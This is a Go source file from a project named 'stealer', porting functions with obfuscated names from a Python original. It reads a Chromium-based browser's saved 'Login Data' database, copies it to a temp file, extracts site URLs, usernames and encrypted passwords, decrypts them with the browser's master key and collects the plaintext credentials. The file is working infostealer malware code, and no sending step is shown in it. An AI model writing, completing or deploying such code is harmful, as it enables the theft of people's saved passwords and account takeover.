package browser

import (
	"database/sql"
	"os"
	"path/filepath"

	_ "modernc.org/sqlite"

	"stealer/internal/crypto"
	"stealer/internal/types"
)

// Passwords porta getP4ssw(path, arg): copia <BasePath><ProfileSubpath>/Login
// Data para um DB temporário, lê logins e decifra password_value (v10/v11).
// A master key já vem pronta (LoadMasterKey no chamador).
func Passwords(b Browser, key []byte, c *types.Collector) {
	pathC := filepath.Join(b.BasePath, b.ProfileSubpath, "Login Data")
	st, err := os.Stat(pathC)
	if err != nil || st.Size() == 0 {
		return
	}

	tmp := randomTempDB()
	if err := copyFile(pathC, tmp); err != nil {
		return
	}
	defer os.Remove(tmp)

	db, err := sql.Open("sqlite", tmp)
	if err != nil {
		return
	}
	defer db.Close()

	rows, err := db.Query("SELECT action_url, username_value, password_value FROM logins;")
	if err != nil {
		return
	}
	defer rows.Close()

	for rows.Next() {
		var url, username string
		var enc []byte
		if err := rows.Scan(&url, &username, &enc); err != nil {
			continue
		}
		if url == "" {
			continue
		}
		pw := decrypt(key, enc)
		c.AddCred(types.Credential{
			Browser:  b.Name,
			Profile:  b.ProfileSubpath,
			URL:      url,
			Username: username,
			Password: pw,
		})
	}
}

// decrypt replica D3kryptV4lU3: em falha (não-v10/v11, v20, blob curto) o
// Python devolve None, que na f-string vira a string "None".
func decrypt(key, enc []byte) string {
	out, err := crypto.DecryptChromium(key, enc)
	if err != nil {
		return "None"
	}
	return string(out)
}
